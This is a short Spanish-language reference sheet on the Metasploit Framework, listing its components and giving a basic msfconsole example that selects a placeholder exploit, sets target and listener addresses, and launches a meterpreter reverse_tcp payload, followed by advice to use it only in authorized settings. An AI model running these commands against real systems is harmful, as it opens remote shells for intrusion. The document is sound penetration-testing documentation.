# Metasploit

**Descripción:**  
Metasploit Framework es un entorno modular para desarrollar, probar y ejecutar exploits, payloads y módulos de post-explotación. Incluye una amplia colección de módulos para explotación, auxiliares, scanners y payloads configurables.

**Propósito:**  
Facilitar pruebas de penetración y evaluación de vulnerabilidades mediante módulos reutilizables que automatizan escaneo, explotación y tareas posteriores a la explotación. También se usa para realizar pruebas controladas y reproducibles en entornos de laboratorio.

**Componentes principales:**  
- `msfconsole`: interfaz de consola principal.  
- `exploits`: módulos que aprovechan vulnerabilidades específicas.  
- `payloads`: código que se ejecuta en la máquina objetivo tras la explotación (por ejemplo, reverse shell, meterpreter).  
- `auxiliary`: módulos para tareas no explotadoras, como escaneo o fuzzing.  
- `post`: módulos para acciones posteriores a la explotación (recolección de credenciales, persistencia, pivoting).

**Ejemplos básicos:**
```bash
# Iniciar la consola
msfconsole

# Buscar un módulo
search type:exploit name:apache

# Usar un módulo y configurar opciones
use exploit/linux/some_exploit
set RHOSTS 10.10.10.5
set LHOST 10.10.14.1
set PAYLOAD linux/x86/meterpreter/reverse_tcp
run
```

**Precauciones y buenas prácticas:**  
- Comprender completamente lo que hace cada módulo antes de ejecutarlo.  
- Usar exclusivamente en entornos autorizados.  
- Mantener registros y evidencia de las pruebas para reporte y remediación.